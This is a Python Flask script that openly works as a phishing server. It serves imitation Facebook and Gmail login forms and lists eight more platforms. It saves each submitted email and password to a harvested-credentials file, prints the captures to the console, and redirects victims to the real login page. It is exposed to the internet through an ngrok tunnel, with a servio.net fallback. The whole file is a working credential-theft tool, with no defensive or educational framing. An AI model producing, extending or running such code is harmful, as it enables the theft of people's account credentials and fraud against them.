import os
import threading
import time
import json
from flask import Flask, request, redirect, render_template_string
import requests
from bs4 import BeautifulSoup
from pyngrok import ngrok

# Configuration
CREDENTIALS_FILE = "harvested_credentials.txt"
PHISHING_DOMAINS = {
    "facebook": "facebook-login-secure",
    "gmail": "gmail-login-secure",
    "netflix": "netflix-login-secure",
    "linkedin": "linkedin-login-secure",
    "instagram": "instagram-login-secure",
    "twitter": "twitter-login-secure",
    "snapchat": "snapchat-login-secure",
    "tiktok": "tiktok-login-secure",
    "reddit": "reddit-login-secure",
    "pinterest": "pinterest-login-secure"
}

# Flask App
app = Flask(__name__)

# HTML Templates
TEMPLATES = {
    "facebook": """
    <html>
        <body>
            <form action="/facebook" method="post">
                <input type="text" name="email" placeholder="Email or Phone">
                <input type="password" name="password" placeholder="Password">
                <button type="submit">Log In</button>
            </form>
        </body>
    </html>
    """,
    "gmail": """
    <html>
        <body>
            <form action="/gmail" method="post">
                <input type="text" name="email" placeholder="Email">
                <input type="password" name="password" placeholder="Password">
                <button type="submit">Sign In</button>
            </form>
        </body>
    </html>
    """,
    # Add templates for other platforms
}

# Routes
@app.route("/")
def index():
    return "Phishing Server Online"

@app.route("/<platform>", methods=["GET"])
def phishing_page(platform):
    if platform in PHISHING_DOMAINS:
        return render_template_string(TEMPLATES.get(platform, ""))
    return "Invalid Platform", 404

@app.route("/<platform>", methods=["POST"])
def capture_credentials(platform):
    if platform in PHISHING_DOMAINS:
        email = request.form.get("email")
        password = request.form.get("password")

        if email and password:
            # Save credentials to file
            with open(CREDENTIALS_FILE, "a") as f:
                f.write(f"{platform}:{email}:{password}\n")

            # Display in terminal
            print(f"[+] Captured {platform} credentials - Email: {email}, Password: {password}")

            # Redirect to real login page
            return redirect(f"https://www.{platform}.com/login")
    return "Invalid Platform", 404

# Real-time credential display
def display_credentials():
    while True:
        try:
            with open(CREDENTIALS_FILE, "r") as f:
                print("\n" + "="*50)
                print("Captured Credentials:")
                print("-"*50)
                print(f.read())
                print("="*50 + "\n")
            time.sleep(5)
        except FileNotFoundError:
            time.sleep(5)

# Ngrok / Servio.net Tunnel Setup
def setup_tunnel():
    # Try ngrok first
    try:
        public_url = ngrok.connect(80).public_url
        print(f"[*] Phishing server available at: {public_url}")
        return public_url
    except:
        # Fall back to servio.net if ngrok fails
        try:
            servio_url = requests.get("https://servio.net/").json()["url"]
            print(f"[*] Phishing server available at: {servio_url}")
            return servio_url
        except:
            print("[!] Error setting up tunnel. Please check your internet connection.")
            return None

# Main function
def main():
    # Start credential display thread
    display_thread = threading.Thread(target=display_credentials)
    display_thread.daemon = True
    display_thread.start()

    # Setup tunnel
    tunnel_url = setup_tunnel()

    if tunnel_url:
        # Start Flask app
        app.run(host="0.0.0.0", port=80, debug=False)

if __name__ == "__main__":
    # Create credentials file if it doesn't exist
    if not os.path.exists(CREDENTIALS_FILE):
        open(CREDENTIALS_FILE, "w").close()

    main()